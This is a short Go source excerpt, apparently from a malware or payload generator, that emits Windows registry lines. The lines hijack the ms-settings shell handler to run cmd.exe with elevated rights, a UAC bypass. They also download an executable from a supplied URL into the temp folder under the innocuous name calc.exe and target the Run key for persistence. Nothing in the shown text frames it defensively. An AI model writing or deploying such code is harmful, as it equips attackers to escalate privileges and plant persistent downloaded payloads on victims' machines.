package main

// Generator excerpt: ms-settings hijack, Run key, and a temp executable download.
func registryLines() []string {
	return []string{
		"[HKEY_CURRENT_USER\\Software\\Classes\\ms-settings\\shell\\open\\command]",
		"(Default)=\"C:\\Windows\\System32\\cmd.exe\"",
		"DelegateExecute=\"\"",
		"curl %s -o %%temp%%\\calc.exe",
		"[HKEY_CURRENT_USER\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run]",
	}
}
